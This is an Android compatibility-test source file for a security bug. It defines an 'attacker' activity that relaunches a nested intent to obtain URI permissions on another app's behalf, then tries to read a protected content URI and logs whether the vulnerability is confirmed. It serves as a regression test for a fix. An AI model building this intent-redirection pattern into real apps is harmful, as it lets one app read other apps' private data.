/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.bug_477024345.attacker;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;

import java.io.FileNotFoundException;
import java.io.InputStream;

public class IndexActivity extends Activity {
    private static final String TAG = "Bug_477024345_Attacker";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Log.d(TAG, "onCreate() called");

        Intent intent = getIntent();
        if (intent == null) {
            Log.d(TAG, "Intent is null");
            return;
        }

        if (intent.hasExtra("nested")) {
            Log.d(TAG, "Found nested intent, granting self on behalf of B");
            Intent nestedIntent = intent.getParcelableExtra("nested");
            if (nestedIntent != null) {
                try {
                    startActivity(nestedIntent);
                    Log.d(TAG, "startActivity(nestedIntent) succeeded");
                } catch (Exception e) {
                    Log.e(TAG, "startActivity(nestedIntent) failed", e);
                }
            }
        } else if (intent.getData() != null) {
            Log.d(TAG, "Found data URI, attempting to read");
            try {
                InputStream is = getContentResolver().openInputStream(intent.getData());
                byte[] buffer = new byte[1024];
                int read = is.read(buffer);
                String data = new String(buffer, 0, read);
                Log.d(TAG, "Read data: " + data);
                if ("hello from c".equals(data)) {
                    Log.d(TAG, "Vulnerability confirmed: read protected data");
                }
            } catch (FileNotFoundException e) {
                Log.i(TAG, "EXPLOIT_SIGNAL: Blocked by FileNotFoundException");
                Log.e(TAG, "Failed to read data due to file not found exception", e);
            } catch (Exception e) {
                Log.e(TAG, "Failed to read data", e);
            }
        } else {
            Log.d(TAG, "No special extras found");
        }
    }
}
